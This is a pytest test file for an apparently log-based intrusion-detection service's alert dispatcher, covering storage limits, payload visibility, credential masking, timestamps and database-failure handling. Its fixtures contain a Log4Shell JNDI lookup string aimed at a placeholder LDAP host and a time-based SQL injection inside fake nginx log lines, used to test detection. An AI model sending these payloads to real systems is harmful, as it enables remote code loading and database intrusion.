"""
©AngelaMos | 2026
test_dispatcher.py

Tests that a detected threat is stored and published whatever
the client puts in the request

nginx passes method names of any length to the upstream and a
response can exceed 2 GiB, so the values written to
threat_events have to fit its columns. SQLite does not enforce
column sizes, which is why the stored values are compared with
the limits declared on the table. The event has to show the
payload that raised the alert, also behind padding, and must
not show credentials. It keeps the time of the request, which
can be long ago when a log is replayed. Also checks that an
alert still goes out when the database refuses the event, and
that the failure is counted

Connects to:
  core/alerts/dispatcher  - AlertDispatcher
  core/ingestion/pipeline - Pipeline
  core/redaction          - redact_query, redact_url
  models/threat_event     - ThreatEvent
  api/threats             - stored events
"""

import json
from collections.abc import AsyncIterator
from datetime import UTC, datetime

import fakeredis.aioredis
import pytest
from httpx import AsyncClient
from sqlalchemy import Integer, SmallInteger, select
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker
from sqlalchemy.inspection import inspect

from app.core.alerts import ALERTS_CHANNEL
from app.core.alerts.dispatcher import AlertDispatcher
from app.core.detection.rules import RuleEngine
from app.core.ingestion.pipeline import Pipeline
from app.models.threat_event import ThreatEvent


INTEGER_LIMITS = {SmallInteger: 2**15 - 1, Integer: 2**31 - 1}

PAYLOAD = "${jndi:ldap://198.51.100.66/a}"
ESCAPED_QUOTE = "\\x22"


def _sqli_line(
    method: str = "GET",
    size: int = 20,
    ip: str = "203.0.113.7",
) -> str:
    """
    Log line for an SQL injection sent with an unusual method or answer
    """
    return (
        f'{ip} - - [22/Dec/2026:23:11:32 +0000] "{method} '
        f'/index.php?id=1%27+AND+SLEEP(5)-- HTTP/1.1" 200 {size} "-" "curl/8.11.1"'
    )


@pytest.fixture
async def redis() -> AsyncIterator[fakeredis.aioredis.FakeRedis]:
    """
    In-memory Redis with pub/sub
    """
    client = fakeredis.aioredis.FakeRedis(decode_responses = True)
    yield client
    await client.aclose()


async def _run(
    line: str,
    redis: fakeredis.aioredis.FakeRedis,
    sessions: async_sessionmaker[AsyncSession],
) -> tuple[dict[str,
                int],
           list[dict[str,
                     object]]]:
    """
    Push one line through the pipeline, returning its counters and the alerts
    """
    async with redis.pubsub() as channel:
        await channel.subscribe(ALERTS_CHANNEL)
        pipeline = Pipeline(
            redis_client = redis,
            rule_engine = RuleEngine(),
            on_result = AlertDispatcher(redis,
                                        sessions).dispatch,
        )
        await pipeline.start()
        await pipeline.raw_queue.put(line)
        await pipeline.stop()

        alerts = []
        while (message := await channel.get_message(timeout = 0.01)) is not None:
            if message["type"] == "message":
                alerts.append(json.loads(message["data"]))
    return pipeline.stats, alerts


@pytest.mark.parametrize(
    "line",
    [
        _sqli_line(),
        _sqli_line(method = "AAAAAAAAAAA"),
        _sqli_line(method = "VERSION-CONTROL"),
        _sqli_line(size = 3_000_000_000),
        _sqli_line(ip = "2001:db8::" + "0" * 60),
    ],
)
async def test_stored_event_fits_its_columns(
    line: str,
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
) -> None:
    """
    No value taken from the request exceeds what its column can hold
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    stats, alerts = await _run(line, redis, sessions)

    assert stats["dispatch_errors"] == 0
    assert len(alerts) == 1

    async with sessions() as session:
        event = (await session.execute(select(ThreatEvent))).scalar_one()

    checked = []
    for column in inspect(ThreatEvent).columns:
        value = getattr(event, column.key)
        length = getattr(column.type, "length", None)
        if length is not None and value is not None:
            assert len(value) <= length, column.key
            checked.append(column.key)
        if type(column.type) in INTEGER_LIMITS:
            assert value <= INTEGER_LIMITS[type(column.type)], column.key
            checked.append(column.key)
    assert {"source_ip", "request_method", "response_size", "status_code"} <= {*checked}


@pytest.mark.parametrize(
    ("query",
     "referer",
     "user_agent"),
    [
        (f"q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        ("",
         PAYLOAD,
         "curl/8.11.1"),
        ("",
         f"https://example.com/?q={PAYLOAD}",
         "curl/8.11.1"),
        ("",
         "-",
         PAYLOAD),
        (f"pad={'a' * 8000}&q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        (f"pad={ESCAPED_QUOTE * 7000}&q={PAYLOAD}",
         "-",
         "curl/8.11.1"),
        ("",
         f"https://example.com/?pad={'a' * 7000}&q={PAYLOAD}",
         "curl/8.11.1"),
    ],
)
async def test_analyst_can_read_the_payload(
    query: str,
    referer: str,
    user_agent: str,
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
    db_client: AsyncClient,
) -> None:
    """
    The text that raised an alert is in the event, wherever the client put it
    """
    line = (
        '203.0.113.7 - - [22/Dec/2026:23:11:32 +0000] '
        f'"GET /search?{query} HTTP/1.1" 200 20 "{referer}" "{user_agent}"'
    )
    await _run(line, redis, async_sessionmaker(db_engine, class_ = AsyncSession))

    [listed] = (await db_client.get("/threats")).json()["items"]
    event = (await db_client.get(f"/threats/{listed['id']}")).json()
    assert event == listed
    assert event["matched_rules"] == ["LOG4SHELL"]
    assert event["request_path"] == "/search"
    assert PAYLOAD in (event["query_string"] + event["referer"] + event["user_agent"])


async def test_event_keeps_the_time_of_the_request(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
    db_client: AsyncClient,
) -> None:
    """
    A log that is read months later does not make its attacks look current,
    neither in the event and the alert nor in the statistics
    """
    line = _sqli_line().replace("22/Dec/2026:23:11:32", "01/Mar/2026:04:05:06")
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    before = datetime.now(UTC).replace(microsecond = 0, tzinfo = None)
    _, [alert] = await _run(line, redis, sessions)

    [event] = (await db_client.get("/threats")).json()["items"]
    assert event["requested_at"] == "2026-03-01T04:05:06"
    assert datetime.fromisoformat(event["created_at"]) >= before
    assert alert["timestamp"] == "2026-03-01T04:05:06Z"

    stats = (await db_client.get("/stats", params = {"range": "24h"})).json()
    assert stats["threats_stored"] == 0


async def test_event_scored_by_the_rules_names_no_model(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
    db_client: AsyncClient,
) -> None:
    """
    Without models there is no version to name
    """
    await _run(
        _sqli_line(),
        redis,
        async_sessionmaker(db_engine,
                           class_ = AsyncSession)
    )

    [event] = (await db_client.get("/threats")).json()["items"]
    assert event["model_version"] is None


async def test_live_alert_shows_the_query(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
) -> None:
    """
    Two attacks on one path can be told apart in the feed
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    _, [alert] = await _run(_sqli_line(), redis, sessions)

    assert alert["request_path"] == "/index.php"
    assert alert["query_string"] == "id=1%27+AND+SLEEP(5)--"


async def test_credentials_are_neither_stored_nor_published(
    redis: fakeredis.aioredis.FakeRedis,
    db_engine: AsyncEngine,
) -> None:
    """
    Tokens in the attacked URL or in the page before it are masked
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    line = (
        '203.0.113.7 - - [22/Dec/2026:23:11:32 +0000] '
        f'"GET /search?token=s3cret&q={PAYLOAD} HTTP/1.1" 200 20 '
        '"https://example.com/reset?code=s3cret&step=2" "curl/8.11.1"'
    )
    _, alerts = await _run(line, redis, sessions)

    async with sessions() as session:
        event = (await session.execute(select(ThreatEvent))).scalar_one()
    assert event.query_string == f"token=***&q={PAYLOAD}"
    assert event.referer == "https://example.com/reset?code=***&step=2"
    assert alerts[0]["query_string"] == event.query_string
    assert "s3cret" not in event.model_dump_json() + json.dumps(alerts)


async def test_alert_is_published_when_the_event_cannot_be_stored(
    redis: fakeredis.aioredis.FakeRedis,
) -> None:
    """
    A refused insert costs the stored row, not the live alert
    """
    def refuse() -> AsyncSession:
        """
        Fail the way a database does that is not running
        """
        raise ConnectionRefusedError("database is down")

    stats, alerts = await _run(_sqli_line(), redis, refuse)

    assert [alert["severity"] for alert in alerts] == ["HIGH"]
    assert stats["dispatch_errors"] == 1
